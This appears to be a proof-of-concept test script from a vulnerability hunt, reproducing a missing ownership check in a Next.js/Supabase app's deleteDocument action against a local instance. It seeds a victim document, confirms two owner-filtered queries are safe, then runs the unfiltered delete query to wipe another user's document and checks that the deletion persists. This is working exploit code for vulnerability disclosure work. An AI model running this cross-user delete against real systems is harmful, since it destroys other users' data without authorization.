// Executes the EXACT Supabase queries from the repo's server actions, using the repo's
// client (@supabase/supabase-js 2.42.0 + anon key, as every action in utils/actions does).
// Clerk auth() in the actions only asserts *some* user is logged in; attacker IS a logged-in
// low-priv user (user_attacker). The flaw is the missing ownership predicate.
import { createClient } from '@supabase/supabase-js';
import fs from 'fs';
const env = Object.fromEntries(fs.readFileSync('/home/hatch/workspace/supanext-cve-hunt/live-repro/keys.env','utf8').trim().split('\n').map(l=>l.split(/=(.*)/s).slice(0,2)));
const supabase = createClient('http://127.0.0.1:3002', env.ANON); // NEXT_PUBLIC anon key, no user JWT - exactly as actions do
const VICTIM_DOC='33333333-3333-3333-3333-333333333333';
let pass=0, fail=0; const check=(n,c)=>{console.log((c?'PASS':'FAIL')+' | '+n); c?pass++:fail++;};
// seed fresh victim doc
await supabase.from('documents').insert([{document_id:VICTIM_DOC,document:'<p>victim doc 2</p>',title:'Victim Doc 2',user_id:'user_victim'}]);
// CONTROL 1: getDocumentById (get-document-id.ts) includes .eq("user_id", attacker) -> must return []
let r = await supabase.from('documents').select('*').eq('document_id',VICTIM_DOC).eq('user_id','user_attacker');
check('CONTROL getDocumentById as attacker returns 0 rows (owner filter present)', Array.isArray(r.data)&&r.data.length===0);
// CONTROL 2: storeDocument (store-document.ts) update includes .eq("user_id", attacker) -> must affect 0 rows
r = await supabase.from('documents').update([{title:'hacked',document:'x'}]).eq('document_id',VICTIM_DOC).eq('user_id','user_attacker').select();
check('CONTROL storeDocument as attacker updates 0 rows (owner filter present)', Array.isArray(r.data)&&r.data.length===0);
// ATTACK: deleteDocument (delete-document.ts) - verbatim query: .delete().eq("document_id", id).select()  [NO user_id]
r = await supabase.from('documents').delete().eq('document_id',VICTIM_DOC).select();
check('ATTACK deleteDocument query deletes VICTIM doc cross-user', Array.isArray(r.data)&&r.data.length===1&&r.data[0].user_id==='user_victim');
// PERSISTED: re-read
r = await supabase.from('documents').select('*').eq('document_id',VICTIM_DOC);
check('PERSISTED victim doc gone on re-read', Array.isArray(r.data)&&r.data.length===0);
console.log(`RESULT ${pass}/${pass+fail} passed`); process.exit(fail?1:0);
